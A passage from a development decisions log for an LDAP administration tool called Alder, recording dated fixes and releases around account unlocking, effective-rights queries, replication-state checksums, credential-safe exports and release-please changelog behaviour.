  restarted container.** `add: olcDbIndex` under `set -eu`, on a cn=config
  that lives in the container's writable layer: any `docker compose restart`
  or host reboot re-applied it, slapmodify failed with "Type or value
  exists", and slapd was never exec'd. `bulk_load` two blocks below already
  guarded itself against exactly this. Now guarded the same way, and proved
  by restarting both OpenLDAP containers.

### 2026-09-27 — 1.23 tells the rest of the product about itself

A sweep for deferred work found that indexes had been added to the comparison
and nowhere else, which is the ordinary way a capability becomes invisible.

- **Preflight was saying "Alder does not create configuration objects"** about
  an object Alder creates, and marking the finding `manualAction` and
  `blocksPortability`. Preflight is exactly where somebody decides whether a
  migration can be automated, so that is a wrong answer rather than stale
  wording. It now asks `config.CreatableKinds` for the target's provider —
  the list, not a second copy of it, because the answer changed in 1.22 and
  again in 1.23 and a copy would already be behind.
- **`config.CreatableKinds` stopped being dead code.** Its own doc comment
  said it existed "for a report and for the documentation to be written
  from", and neither had been. It is now what preflight asks and what the
  README sentence is written from. An exported helper nobody calls is a claim
  about the code that is not true.
- **The README said Alder creates one kind of configuration object.** Two,
  since 1.23, and the second is the one that works on both servers.

### 2026-09-27 — 1.27, asking about another identity, and the bundle

**The `as=` control.** The backend had answered this question since 1.19 and
the interface had never asked it. What made the UI work more than plumbing is
one fact about the backend: the subject reaches exactly one thing, the
effective-rights control. The rules, and Alder's marks on them, come from the
target DN alone.

- **Only the verdict changes, and the screen says so.** A relabelled verdict
  above an unchanged rules list reads as an answer about that identity. It is
  not: access rules are about an entry. The sentence above the rules is not
  decoration — without it this feature would be the exact failure the access
  view was written to avoid.
- **No control where the server does not answer.** On OpenLDAP the response is
  byte-identical whatever identity is named. A control that changed nothing
  would make Alder's reading of rule text look like a server's answer about a
  person. Not a disabled field with a tooltip either: the report already
  carries the server's own note in the verdict's place, and a second paragraph
  saying the same thing is one more line on a screen the last audit called
  long.
- **The verdict is labelled by what the UI asked, not by what the server
  echoed.** The handler fills a blank `as` with the session's own bind DN
  before it asks, so `effective.subject` is non-empty for every bound session
  and cannot tell "me" from "somebody else". Reading it that way is why the
  panel already said "this identity" to a person asking about themselves —
  dead code since 1.19, found while writing this.
- **Somebody else's verdict loses the success tint.** Neutral, not warning:
  nothing is wrong, the panel is simply about a different person. Green says
  "you are fine" and it would be saying it about the wrong person.
- **A subject that is not a DN is refused with a 400.** The only authzID the
  driver builds is `dn: <DN>`. 389 DS answers a malformed one with an error
  code where the rights letters go, which reaches the reader as "the server
  declined to say" — a sentence about access, describing a typo.
- **Not done, and it needs a decision:** asking about *anonymous*. The driver
  already sends `dn:` with no DN for an empty subject, which is how the control
  names an anonymous requester, but the handler turns blank into the session's
  own bind. Reaching it needs a sentinel and therefore a wire-contract change.

**The bundle is not split, and the warning limit is raised instead.** Measured
on this branch with a sourcemap build attributing every emitted byte: 832 kB
raw, 241 kB gzip, ~200 kB brotli, and Fiber compresses the response. 61% is
vendor — react-dom alone is 182 kB, TanStack ~119 kB, radix ~80 kB, lucide
33 kB already tree-shaken; there is no highlighter, no diff library and no date
library. A *complete* route-level split of all ten views moves at most 260 kB of
app code and leaves an entry chunk of ~546 kB, which trips the 500 kB warning
anyway. A split that ends in "and then raise the limit" is not an answer to the
warning, and it would trade instant view switches for a Suspense spinner in a
tool that is offline-first and loaded once from an internal host.

`chunkSizeWarningLimit` is 1000: a ceiling with about 170 kB of headroom, not a
silencer. Whoever trips it should measure again rather than raise it again.
`embed.FS`, the GoReleaser assertion and the CSP were all checked and none of
them would have blocked a split, so if this is ever revisited the blocking work
is known to be small.

**A missing asset is a 404 now, not the page.** Found while investigating the
split, and it stands on its own. `NotFoundFile` answered every unrecognised
path with index.html, which is right for a client-side route and wrong for
`/assets/index-ABC123.js`: a hashed filename is a content claim, and answering
it with an HTML document and a 200 turns "that file is gone" into a syntax
error at the point of use. The case is real — a tab left open across a deploy
asks for the previous build's chunks by name — and it is what would have made a
split hard to do safely.

### 2026-09-27 — a second review, and what it found in the first

Six findings survived refutation. Two were found by *mutation* rather than by
reading — a test was copied into an isolated module, the code under it was
broken, and the suite was watched to see whether it noticed. Both times it did
not. That is worth adopting as a habit: a green suite is evidence only if
something has checked that it can go red.

- **`errors.Unwrap` on an `errors.Join` value returns nil.** The access and
  policy handlers both did `s.fail(c, errors.Unwrap(err))` on the
  entry-unreadable branch, so `s.fail` matched nothing and every unreadable DN
  answered "Something went wrong" with a 500 — on the two screens where the
  difference between a typo and a permissions problem is the thing the reader
  came for. Joined errors implement `Unwrap() []error`, not `Unwrap() error`;
  `errors.As` walks them correctly, so the fix is to pass the error itself.
  Pre-existing since 1.19/1.21, and reproduced against the harness.
- **A storage scheme is a password's, not every secret's.** Adding the
  configuration secrets to `schema.sensitiveAttrs` had a tail: the entry view
  reports the RFC 2307 `{scheme}` beside a withheld value, and an unprefixed
  value as "stored in the clear". `olcSyncrepl` begins with slapd's ordering
  prefix, so it reported a hash scheme called "0"; `olcDbCryptKey` has no
  brace, so it reported a secret stored in the clear. Both are sentences about
  a value the rule does not cover. `valueSchemes` is now asked only of the
  attributes that really are passwords.
- **The scope sentence pointed at a verdict that was not there.** It said
  "only the verdict above is about cn=X" whenever a subject was named,
  including when 389 DS declined the question — which is not an edge case:
  every non-root bind asking about another identity gets a numeric error code
  where the rights letters go. The sentence now takes whether a verdict exists
  and words the other case for itself.
- **`dnEquals` compared two strings written by different hands.** The bind DN
  is what the operator typed on the connect screen, kept verbatim; the subject
  is what the picker returned in the server's own spelling.
  `cn=admin, dc=alder, dc=test` against `cn=admin,dc=alder,dc=test` printed
  "— not you" over a person's own rights. Now folded around the separators.
  Not RFC 4517 matching, which needs the schema and belongs on the server.
- **`TestTheRealAssetIsStillServed` asserted only the status code.** A handler
  that answered every path with index.html and a 200 passed all four web
  tests while the application could not boot. It now asserts the content type
  per extension, and that mutation fails it.
- **Nothing exercised the `as=` control end to end.** The query parameter
  could be deleted from the client and fourteen tests stayed green: what was
  pinned was the pure functions and two presentational components, not the
  line that connects them. The request and its cache key are now built by
  `accessQuery` / `accessQueryKey` — a function a test can hold to account,
  where a literal buried in a `queryFn` could not be.

### 2026-09-27 — replication's running state is not configuration

CI caught this the first time the replication branch was tested against a
main that already had the four-server harness in it: two captures of an
unchanged 389 DS configuration produced different checksums. It passed
locally and failed in CI, which is the signature of a race, and the race was
real — whether an exchange happened to land between the two reads.

A replica entry and its agreements sit in `cn=config` and carry counters and
timestamps the server rewrites every time it replicates anything. Measured
against the running harness rather than guessed: `nsState`,
`nsds5ReplicaChangeCount`, `nsds5replicaChangesSentSinceStartup`,
`nsds5replicaLastUpdateStart` and `...End` all moved across a single write.
`nsDS5ReplicaName` goes with them for a different reason — it is generated
per instance, so two servers never agree on it and a comparison would report
a difference nobody can act on.

They are skipped now, through the `skipped` set the classifier already had
and neither model used. Nothing is lost: `internal/replication` reports every
one of them, as state, which is what they are.

The wider point is the one worth keeping. **This was not a bug the replication
feature introduced; it was a bug the replication harness exposed.** Any 389 DS
that actually replicates — which is most of them — had an unstable
configuration snapshot, and snapshot-and-compare is a headline feature. Two
servers alone could never have shown it. That is the harness doing the job it
was doubled for, on the first run after the merge.

The conformance case that found it depended on timing, so there is now one
that does not: three writes between the two captures, so the supplier really
does exchange something with its consumer while we look.

### 2026-09-27 — the release notes were wrong, and why

A check of what v1.26.0 actually shipped, run independently of anyone's account
of it, found that commit `6d74230` (#139) carried **eight distinct changes**
under one `feat(replication):` subject with no `BEGIN_COMMIT_OVERRIDE` block.
release-please therefore emitted exactly one changelog line for roughly 7,100
added lines across 39 files.

Unannounced, among them: a **credential-disclosure fix** — the entry viewer and
every LDIF export had been serving `olcRootPW` and a whole `olcSyncrepl` value,
which carries the consumer's bind password in the clear. `SECURITY.md` promises
the changelog will say so plainly, and it did not. Also unannounced: a
user-facing access-control feature, an input validation narrowing on an existing
endpoint, the 500-instead-of-404 fix, the hexadecimal change-sequence fix, and
the `/assets/` 404.

The changelog and `docs/COMPATIBILITY.md` are corrected by hand, marked as
added after the release, with the reason stated at the top of the section
rather than quietly. The release itself is untouched.

**The rule this leaves.** The override block is not decorative and it is not
only for the version number. A squash whose body is a list is a squash that
needs `BEGIN_COMMIT_OVERRIDE`, with one conventional-commit line per change
inside it — the three PRs merged before this one each carried the block and
each produced three to five changelog lines. A stacked branch is exactly where
this goes wrong, because the branch accumulates changes that have nothing to do
with its title.

Two smaller things from the same check, both correct and recorded so they are
not rediscovered: `Release-As` worked this time (nothing follows it in the
message, which is what broke 1.18.0), and the version stamping is right —
`.goreleaser.yaml` passes `-X main.version={{ .Version }}` and the workflow
checks out the release tag, so a release build reports 1.26.0.

### 2026-09-27 — 1.29, the two things the audit earned

Both come from the black-box walk of "this account cannot log in, why", and
both were measured before they were fixed.

**Clearing a lock.** The report already names the attribute that holds the
lock — it has to, to say the account is locked — and that is where it stopped.
The entry viewer filed the attribute under "operational, kept by the
directory, **yours to set**", no editor offered it, the password dialog did
not mention it, and the only way out was a hand-written LDIF modify in the
import screen. Seventeen interactions between knowing the answer and applying
it, against three.

- **The change is derived by the server**, carried on the report beside the
  state it came from, for the reason every other change is: one code path
  builds what gets sent, and the LDIF the operator confirms is rendered from
  that record. The browser builds no LDIF.
- **What is removed depends on what the entry holds.** `pwdAccountLockedTime`
  takes `pwdFailureTime` with it, because the overlay re-locks at
  `pwdMaxFailure` and an operator who unlocked an account does not expect the
  next single failure to lock it again. `nsAccountLock` stands alone, and is
  deleted rather than set to `false`, which would leave a value that reads as
  though somebody meant something by it.
- **An attribute the entry does not hold is never named.** A delete of an
  absent attribute is an error on both servers, so naming it would turn a
  working unlock into a refusal.
- **A lock Alder does not recognise gets no change**, and the dialog says so.
  A change invented for an attribute Alder has never seen would be a write
  nobody asked for, on the screen whose whole point is that it reports.

**Making a failure visible.** The audit reported nine failed requests with
"zero words on screen and zero in the console", and proposed adding error
surfaces. Reproducing it first showed the diagnosis was wrong in a useful way:
the error surfaces exist and do render. What was wrong was the timing and the
header.

Measured, with the harness 389 DS paused: `POST /search` took **thirty
seconds** to return 502, and the retry policy spent two more of them — ninety
seconds before any screen was allowed to say something had gone wrong. And
`GET /session` answered **200 in 1.6 milliseconds** reporting a healthy bind
throughout, which is why the header went on saying "Bound as cn=Directory
Manager" to a directory that had stopped answering.

- **An answer the server gave is never retried.** An `ApiFailure` means Alder
  answered; retrying costs another full operation timeout and changes
  nothing. A failure that never reached Alder is worth one retry.
- **Every failure is written to the console, unconditionally**, from the query
  and mutation caches rather than from each view. The first place anybody
  looks said nothing at all.
- **The header watches what the requests are doing**, because it cannot ask
  the session: a session is an object in memory. It shows nothing until
  something fails upstream, and then names it and offers Reconnect — the cure
  the interface had never suggested. A 403 or a 404 does not count: an
  indicator that cries wolf over the ordinary business of the day gets
  ignored, which is worse than not having one.

The server-side thirty-second timeout is unchanged and deliberate: a real
search can legitimately take that long. What changed is that Alder no longer
waits three times over, and says so when it gives up.

### 2026-09-27 — what the review of 1.29 found

Eight findings survived refutation. Three mattered, and one of them made the
feature useless in the only case it was built for.

- **`pwdFailureTime` is `NO-USER-MODIFICATION`, and the unlock was deleting
  it.** The reasoning had been: the overlay re-locks at `pwdMaxFailure`, so
  clear the counted failures too. The directory owns that attribute, so the
  server refused the modify with a constraint violation — and a modify is
  atomic, so the lock was not cleared either. An account only carries
  `pwdFailureTime` when the overlay is what locked it, so **every real
  OpenLDAP lockout was unfixable**. It was also unnecessary: deleting
  `pwdAccountLockedTime` alone unlocks, and the overlay discards the failure
  times itself.
- **The conformance case could not see it, because it faked a lock shape the
  server never produces.** Writing the attribute as an administrator gives
  `pwdAccountLockedTime` with no `pwdFailureTime`. There is now a case that
  makes the *server* do the locking — five bad binds against the one account
  the harness holds to a strict policy — and it fails on the old code with
  `Constraint Violation (code 19)`. The lesson generalises: a fixture built by
  writing the state a server would have written is not the same as the state,
  and the difference is exactly where the defects live.
- **389 DS's automatic lockout was reported as no lock at all.** The state
  reader only looked at `nsAccountLock`, so the commonest lock on that server
  — failed binds reaching `passwordMaxFailure`, after which the server sets
  `accountUnlockTime` — left the dialog with nothing to say, and the table
  entry meant to clear it could never be reached. It is a lock while that
  time is still in the future.
- **A consumer refuses replicated password-policy operations.** Found because
  the new test locks an account by failing binds, which makes the supplier
  write lockout state and try to replicate it. 389 DS rejects that on the
  consumer unless `passwordIsGlobalPolicy` is on — and the agreement then
  falls into "Error (16) … connection error. Backing off", which stalls the
  **whole** agreement. One locked-out account silently stops replication for
  everything. The harness sets it on the consumer, in `replicate.sh` rather
  than in the policy seed, because `cn=config` does not replicate: it has to
  go on the server doing the rejecting. Any replicated 389 DS where accounts
  are ever locked out needs the same.
- **Any success cleared the health badge, including from requests that never
  touch the directory.** `/session`, `/schema` and `/source` all answer 200
  from memory in single-digit milliseconds while the directory is down —
  `/session` refetches on window focus, so looking away and back restored
  exactly the false claim the indicator was built to remove. They are
  excluded by name, which is the weak point and is written down as such; the
  honest fix is for the server to say which responses involved directory I/O.
- **The new console line logged `error.detail`, which can quote a password.**
  An LDIF parse error echoes the offending source line, and a line can be
  `userPassword: …`. Verified against the running server. It logs the status,
  the code and the message now — the dialog still shows `detail` on screen,
  where it is not written down. Rule 6 does not stop being true because the
  log is in a browser.

The re-walk of the audited task measured **2 interactions**, not the 3 the
change claimed, and the same 2 on both servers.
### 2026-09-27 — 1.28, asking about anyone unauthenticated

The piece 1.27 left open, and it needed a wire-contract change, which is why
it waited for a decision.

- **A reserved word, not an authzID and not a second parameter.** The
  effective-rights control identifies an unauthenticated requester by an
  authorization identity carrying no DN at all, so the question genuinely has
  no DN to put in `as`. The options were exposing the authzID forms (`dn:`,
  `u:`) in the API for the sake of one case, a second boolean parameter that
  can contradict the first, or one reserved value. `as=anonymous` is the
  reserved value, and it is safe to reserve because a DN always contains an
  equals sign — nothing a person could legitimately type collides with it.
- **`askedAbout` on the report.** Alder describing its own request, which is
  unambiguous where `effective.subject` is not: a server answering the
  anonymous question echoes no subject, because there is none, and so does a
  server that declines. Without it a client could not tell the anonymous
  answer from a declined one.
- **It is worth having, and that was checked before it was built.** 389 DS
  answers the question meaningfully — on the harness, entry rights `none` and
  all 61 attributes denied for an unauthenticated client. That is the seeded
  access rules being confirmed rather than assumed, and it is the one question
  on this screen an operator asks about an entry they did not expect to be
  readable.
- **One click, not a field to type into.** The identity has no name, so
  there is nothing to type; the button sits where the reset sits when a
  subject is in force.

### 2026-09-27 — what the review of 1.28 found, and one thing it found in 1.20

- **`effective.subject` is Alder's own request value, not the server's.** The
  Get Effective Rights response carries only the rights; there is no subject
  in it to echo. The 1.28 prose said the opposite — in `api/openapi.yaml`,
  which is the contract third parties read — and the documentation and a test
  comment repeated it. Corrected, and the schema's own description now says
  plainly not to compare the field against what you asked for.
- **The consequence, which is older than 1.28:** the warning in the verdict
  panel that says "the server answered about X, which is not what was asked"
  can never fire. Both sides of the comparison come from the same request
  string, unnormalised on either side. It shipped with effective rights in
  1.20 and has been dead ever since. Deleted rather than repaired: a guard
  that cannot fire is worse than none, because it reads as a check that has
  been done. `askedAbout` is the honest version of the same idea.
- **`strings.EqualFold` and `toLowerCase` do not agree.** EqualFold applies
  Unicode simple folding and matches U+017F LATIN SMALL LETTER LONG S against
  "s", so `anonymouſ` reached the server as the reserved word while the
  browser read it as an identity of that name — and the screen headed a
  genuinely anonymous verdict with a name nobody had asked about. The match is
  ASCII-only now, on both sides, and a conformance case holds the server to
  it.
- **"Strictly narrower than the administrator's" was not enough.** Proved by
  mutation: replacing the empty subject with a real service account's DN kept
  the test green while the dialog printed "what an unauthenticated client may
  do" over a bound account's rights. The assertions are now the two things
  only the real anonymous answer has — no subject at all, and entry rights
  `none`.

### 2026-09-27 — 1.30, the last three audit findings, and what closing them exposed

The audit's two critical findings were closed in 1.29. These are the three
that were left, plus a scope violation found while closing the second one.

- **The unlock is offered where the badge is.** The red "account locked" badge
  is read from attributes already in hand, so it costs nothing and appears
  before anything is opened; the change that clears the lock is derived by the
  server, so the header asks for it. One extra request on a locked entry and
  none on any other. It renders nothing until the report says there is a lock
  it knows how to clear — a button that appears and then fails is worse than
  no button, because the Policy dialog is where an unrecognised lock gets
  explained in words. Locked entry to cleared lock: **two interactions**,
  against the seventeen the audit measured.

- **Operational is not the question the editor was asking.** Whether the
  server will accept a write is answered by NO-USER-MODIFICATION and nothing
  else. The editor excluded every operational attribute instead, so the
  viewer's heading — "operational, kept by the directory, **yours to set**" —
  was contradicted by the editor one click away, and a locked account could
  not be unlocked from the screen that named the attribute. The exclusion is
  now `readOnly`, a withheld secret, or Alder's own decision; a settable
  operational field carries a "kept by the directory" badge, because the
  server may change it back and an operator should know that before typing.

- **Two attributes were writable that the decisions log says Alder does not
  write.** Found while doing the above, and older. `aci` is operational and
  settable, so the attribute picker offered it on every 389 DS entry that did
  not already carry one; `olcAccess` is an *ordinary* attribute of an OpenLDAP
  database entry, so nothing filtered it anywhere and `olcDatabase={1}mdb`
  opened as four editable text boxes of access rules, `{0}` ordering prefixes
  included. Reading access rules is 1.19; writing them is out of scope, and
  the reason is that an access rule is the one change that can lock every
  administrator out, with first-match-wins ordering that makes a
  correct-looking single edit change the meaning of every rule after it. The
  new `elsewhere` field on an attribute's kind carries *why* an attribute is
  shown and not editable, so the viewer prints a sentence instead of leaving
  an absence to be discovered — which is the same dead end the audit found
  around `nsAccountLock`, from the other direction. The subschema definition
  attributes are held back the same way, and for a related reason: a schema
  change is an add or a delete of one definition, and a text box holding a
  thousand of them can only express a replacement of the lot.

  By name, which section 3 otherwise forbids. That rule is about detecting
  what a server can do; this is a statement about what Alder chooses to write,
  and both attributes are named in the charter itself.

- **"Still waiting" is a status; the failure badge was a post-mortem.** An
  LDAP operation gets thirty seconds, so the honest version of the badge has
  to appear while the request is outstanding rather than after it has given
  up. The query cache reports what is in flight, the header names the oldest
  such request after four seconds and counts the seconds after that. Per
  request rather than by a count of them: a count never reaches zero during
  ordinary navigation, which would make every busy moment look like a stall.
  A failure outranks a wait — "not answering" is established, "still waiting"
  is being established, and letting a retry downgrade the first would walk the
  indicator backwards while things got worse.

- **`(code 200)` was not a result code.** go-ldap numbers its own client-side
  conditions from 200 in the same field the protocol's result codes live in: a
  dead socket is 200 "Network Error". The audit read it as an HTTP 200 in a
  message about a failure, which is a fair reading. Those numbers are no
  longer printed as result codes and no longer sent as `ldapCode`, and the
  message for one says the directory did not answer rather than that it
  returned an error — two different things to go and look at.

- **The policy attributes are asked for the way each server spells them.** A
  search returns an attribute name as it was requested, and the unlock is
  built from the name the entry came back with, so asking in lower case
  produced an LDIF preview reading `delete: nsaccountlock` under a viewer that
  had just said `nsAccountLock`. Matching is still on the folded name, as it
  has to be.

### 2026-09-27 — what the review of 1.30 found

Five lenses over the diff, each finding refuted by a separate agent. Five
survived, and all five were real. Two of them were defects this work
introduced; two were older, and one of those -- a whole-schema replace
reachable from the entry editor on OpenLDAP -- is the same mistake as the
access rules, in the attribute one tree away from the one that was fixed.

- **An access rule was rendered twice, in two contradictory groups.** The
  viewer's five headings are five independent filters, and `olcAccess` is an
  *ordinary* attribute of an OpenLDAP database entry — not operational — so
  holding it back from the operational groups alone left it under Optional as
  well: once with the sentence saying there is no field for it, once without.
  The property worth testing is not which heading an attribute gets but that
  the headings partition the entry, so that is what the test asserts, and the
  mutation that removes the new filter turns it red.

- **The in-flight count could leak, and one leaked entry pins the badge on for
  the session.** Counting `fetch` events up and `success`/`error` events down
  is only correct if every fetch ends in one of those two, and a query removed
  mid-flight or paused because the browser went offline does not. It is now
  reconciled: every cache event hands over the whole list of what is running,
  and whatever is no longer in the answer is no longer in flight. That cannot
  drift from the cache, because it *is* the cache.

  The same change fixed the counter walking backwards. The badge counts the
  wait, not the request: a wait begins at the oldest request running when it
  began and only moves earlier, so one request of several returning no longer
  makes the number jump down, which reads as a broken clock rather than as
  progress.

- **The list of attributes Alder will not write named the wrong half of the
  schema.** `objectClasses` and `attributeTypes` are the *subschema's*
  spellings, and on OpenLDAP the subschema is a generated view whose
  attributes are NO-USER-MODIFICATION -- so covering them covered the half
  that was never reachable. The schema slapd actually writes is
  `cn={0}core,cn=schema,cn=config`, carried by `olcAttributeTypes` and
  `olcObjectClasses`, which slapd's own configuration schema declares as
  ordinary user attributes: no operational usage, no NO-USER-MODIFICATION.
  Exactly the `olcAccess` shape, one entry away, and measured on the harness
  before the fix that entry opened as fifty-two text boxes holding the core
  attribute definitions. One character changed in one of them would have sent
  a replace of the whole set. Older than this release, and closed by the same
  rule that closed the access rules; the conformance case now reads the
  writable location as well as the generated one.

- **The overwrite warning started firing on attributes the server moves by
  itself.** The banner says "applying them will overwrite the newer values",
  which is a sentence about a colleague. Once the editor offered the settable
  operational attributes, they entered the baseline the banner is computed
  from -- and a failed bind bumps `passwordRetryCount` and
  `retryCountResetTime` on 389 DS with nobody touching anything. Somebody
  editing a description while the account's owner mistyped their password
  twice would have been warned about overwriting an attribute the pending
  change does not mention. Operational attributes now count only when the
  draft touches one too, which is a genuine collision and is exactly what the
  banner is for.

Refuted, and changed anyway, because each was cheap and left the thing more
consistent than it found it: the changeset error path now withholds a
client-side code exactly as the single-change path does; `RequirementsView`
describes only the attributes it actually offers, rather than documenting ones
the same response declined; `IsClientSide` is the library's own numbers (200
to 206) rather than everything above 199, because swallowing a result code the
directory really sent is the more expensive mistake; and `resetHealth()` runs
after the disconnect requests rather than before them, so it is not undone by
what they record.

One finding was refuted and stayed refuted: the compact tooltip does not need
`safeText`, because the attribute name in it is adopted from the entry only
when it folds equal to one of five ASCII constants, and no character
`safeText` strips can survive that. The call was added regardless — escaping
every rendered directory string is a habit worth keeping unconditional, and
an exception that needs a paragraph to justify is an exception somebody will
get wrong later.

### 2026-09-27 — releasing 1.30.0, and why the changelog nearly said three lines

- **`BEGIN_COMMIT_OVERRIDE` is ignored when the squash subject is itself a
  conventional commit.** Three for three each way, in this repository's own
  history: `A refusal says where to look (#136)`, `Password policy and
  account state, read (#135)` and `Effective rights: asking the server
  (#133)` all carried an override block under a subject release-please
  cannot parse, and every line of every block reached the 1.26.0 changelog.
  `feat(access): … (#140)`, `feat(policy): … (#142)` and `feat(entry): …
  (#144)` carried blocks of five, seven and twelve lines under subjects it
  can parse, and all three were dropped for the subject alone — twenty-four
  changes rendered as three lines.

  So the rule for this project is: **a squash whose body carries an override
  block must have a subject that is not a conventional commit.** The subject
  is what the tool reaches for first, and a parseable one stops it looking
  further. The note in the 1.26.0 changelog blamed a missing block for that
  release's single line; this is the other way to get the same result, and it
  is the easier mistake to make, because a conventional subject is what every
  other rule in this repository asks for.

  `Release-As:` is unaffected — it is read from the raw message whatever the
  subject looks like, which is how `chore: release as 1.18.0 (#128)` worked.

- **Released as 1.30.0.** release-please proposed 1.27.0, being one minor bump
  from 1.26.0, while the documentation names 1.28, 1.29 and 1.30 as the
  milestones since. Forced to the highest of them, exactly as 1.18.0 was, so
  that no statement already written becomes untrue; 1.28 and 1.29 are
  milestone numbers with no tag of their own.

  1.27 is *not* one of them, and the compatibility notes said it was. Asking
  `GET /access` about another identity shipped inside 1.26.0 — it was part of
  commit `6d74230`, which is where that release's eight-changes-one-line
  problem came from. Corrected in `docs/COMPATIBILITY.md`.

- **The changelog for this release was written before the tag, not after it.**
  1.26.0 was corrected afterwards, with a note in the changelog explaining
  why the entries appeared late. Doing that twice would make it a habit
  rather than an accident.

### 2026-09-28 — the correction to yesterday's release note, from the tool's own log

The entry above claimed `Release-As:` is read whatever the subject looks
like. It is not, and the run that was supposed to act on it says so:

```
commit could not be parsed: af47513 Release 1.30.0, and the reason its
  changelog nearly said three lines (#149)
error message: Error: unexpected token ' ' at 1:2
...
PR #143 remained the same
```

An unparseable subject does not make release-please look harder; it makes
release-please **drop the commit entirely**, footer and all. So the version
stayed at 1.27.0 and the release did not move.

The complete rule, which the two halves only make sense together:

- A commit whose subject is a conventional commit is read from the subject,
  and a `BEGIN_COMMIT_OVERRIDE` block in its body is ignored.
- A commit whose subject is not is dropped, **unless** it carries an override
  block, which then supplies the conventional lines in its place. That is how
  `A refusal says where to look (#136)` put two entries in the 1.26.0
  changelog.
- `Release-As:` is only honoured on a commit that survives one of those two
  paths. `chore: release as 1.18.0 (#128)` did; this one did not.

So an override block needs an unparseable subject, and a `Release-As:` footer
needs either a parseable one or an override block to travel with. Getting
that backwards costs a release cycle and is invisible until the version does
not change.

### 2026-09-28 — the UI refresh, and the status light in it

Eight pull requests restyled the screens: a fade-in shell, an eyebrow label
above each title, larger headings, a gradient behind the connection form.
Merged, with three things put right afterwards.

- **A green dot labelled "Live directory session", hard-coded.** It would
  have stayed green while the directory was unreachable and the header two
  inches away said "the directory is not answering". That is the fault 1.29
  was built to remove -- a session object in Alder's own memory answering for
  a directory that had stopped answering -- and a decorative version is
  worse, because it does not even read the session. Replaced with the one
  thing the overview can state from what it holds: whether the session is
  read-only.
- **The access dialog announced its own name twice**, as eyebrow and as
  title, which a screen reader reads out in full both times.
- **The fade-in ignored `prefers-reduced-motion`.** For some readers that
  setting is the difference between using a page and feeling ill, and an
  administration tool has no business spending it on a 240ms flourish.

The eyebrow wording is left as it arrived -- "Directory intelligence",
"Portable intent", "Safe migration planning" -- because it is taste rather
than a claim, and it is not mine to overrule. It is worth saying that it
reads like a brochure beside the rest of the product's voice, which is plain
to the point of flatness on purpose.

### 2026-09-28 — the three critical findings of the second UI audit

An audit of "bring the replica's indexes into line with the primary", run
against OpenLDAP at both ends — the first audit of any kind on that server.
The report is `docs/ui-audits/2026-09-28-indexes-on-a-replica/`. Fifty-four
interactions against an ideal of eleven, and forty-six of them before the
operator saw the drift they came for.

- **An export released cleartext credentials, and the screen beside it said
  to use one.** The entry viewer withholds `olcRootPW`, then said *"Sensitive
  attributes are omitted; use Export if you need them"* — and Export with
  "include sensitive attributes" wrote the root password in plain text and
  the replication bind password inside an `olcSyncrepl` value. The 1.26 fix
  had added the configuration tree's secrets to the set that option releases;
  that set was written for password *digests*, where an export you can
  restore from is a real need.

  The rule is now per value, not per attribute, because the attribute cannot
  tell you: `olcRootPW` holds `{SSHA}…` on one server and the password itself
  on the next. A value carrying an RFC 2307 `{scheme}` prefix is a digest and
  may travel; a value without one *is* the password and never does. That is
  the same reading the entry viewer already shows an operator — it prints the
  scheme as a badge, or the words "stored in the clear" — applied where it
  has consequences. A short list is refused whatever it looks like:
  `olcSyncrepl` and friends carry a credential inside a longer string, and
  key material is not a digest of anything.

  Consequence worth stating plainly: on a server that stores passwords
  unhashed, an export now carries no password at all. The harness's OpenLDAP
  is such a server, so the conformance case proves both halves at once —
  389 DS stores `{PBKDF2-SHA512}` and the digest travels, OpenLDAP stores the
  password and the export names it and leaves it.

- **A capture was destroyed by disconnecting, which made the feature's own
  headline task impossible.** Alder can only capture the server it is
  connected to, so comparing two servers *requires* holding one across a
  disconnect. `bench.clear()` on disconnect had a stated reason — the next
  session in this tab may be a different operator on a different server — and
  the reason was real while the cost was never weighed: the audit lost its
  capture and spent eighteen interactions recovering by round-tripping a file
  through the filesystem.

  The bench survives a disconnect now, and each document says which server it
  came from instead. The worry was never that the document is present; it was
  that nobody could tell whose it was. Recorded client-side, not in the
  document, because the document's bytes are checksummed and comparable
  across servers.

- **Disconnect answered 503 and said nothing, three ways at once.** The
  request was queued behind the in-flight gate that exists to protect the
  *directory*, though letting go of a session is a delete from a map in
  Alder's own memory — so exactly when Alder was busy, an operator could not
  let go. It then awaited `invalidateQueries()`, which refetches every live
  query against the directory being abandoned, so the screen sat there for
  the full operation timeout. And it called the API outside the query and
  mutation caches, so 1.29's "every failure is written down, once, in one
  place" never saw it.

  Three fixes: the routes that ask the directory nothing bypass the gate;
  nothing is refetched on the way out, the cache is dropped; and the
  disconnect is a keyed mutation like every other write. One click now, and a
  failure reaches the badge and the console.

### 2026-09-28 — the release-note rule from 2026-09-27 was wrong, again

Yesterday's entry said release-please ignores an override block when the
squash subject is itself a conventional commit, and offered a three-for-three
table. Merging #155 refuted it: a **non**-conventional subject, a correctly
formed block of seven `fix:` lines, and the run said

```
commit could not be parsed: d30657b An export that cannot leak a credential…
✔ Considering: 0 commits
✔ No commits for path: ., skipping
```

so no release pull request was opened at all. The rule as written would have
predicted the block being used.

What the ten merges since 1.19 actually show, as shapes rather than as a
theory:

| shape | outcome |
|---|---|
| block, nothing after `END_…`, unparseable subject | the block is used — every line reaches the changelog |
| block, git trailers after `END_…`, conventional subject | the **subject** is used; the block is silently ignored |
| no block, the marker only mentioned in prose | the commit is dropped entirely |
| block, git trailers after `END_…`, unparseable subject | the commit is dropped entirely |

Two things follow that are worth acting on, and one that is not yet known.

- **Never write the marker in prose.** `Release 1.30.0, …` (#149) and
  `fix(ui): a status light…` (#154) both merely *described* the mechanism in
  their commit bodies, and both were dropped — taking a `Release-As:` footer
  with them, which is why 1.30.0 had to be driven by hand.
- **Put nothing after `END_COMMIT_OVERRIDE`.** The three commits whose blocks
  reached the changelog end there. The ones that carry `Co-Authored-By:` and
  `Claude-Session:` after it do not, unless the subject rescues them.
- **Not established:** why `docs: say what v1.26.0 actually shipped (#141)`
  was dropped when `feat(access): … (#140)` in the same shape was not. I have
  guessed at this mechanism twice now and been wrong twice; it is written
  down here as unexplained rather than explained away.

The reliable path does not depend on any of it: **drive the release pull
request by hand** — set `.release-please-manifest.json`, rewrite the
`CHANGELOG.md` section, retitle, merge — which is how 1.30.0 shipped with
twenty-four accurate entries. Check the release run's log after every merge;
`gh run view <id> --log | grep "could not be parsed"` is the whole check.

### 2026-09-28 — indexes get a door (1.32)

The second UI audit's M4: creating an index was possible from 1.23 and only
from inside a configuration comparison, where a row appeared if this server
differed from a snapshot of one that already had the index you wanted. So
the feature was really "copy an index another server has", and the ordinary
reason to add one — a slow search you have just diagnosed — had no path at
all. The auditor looked on the database entry, in the editor and on the
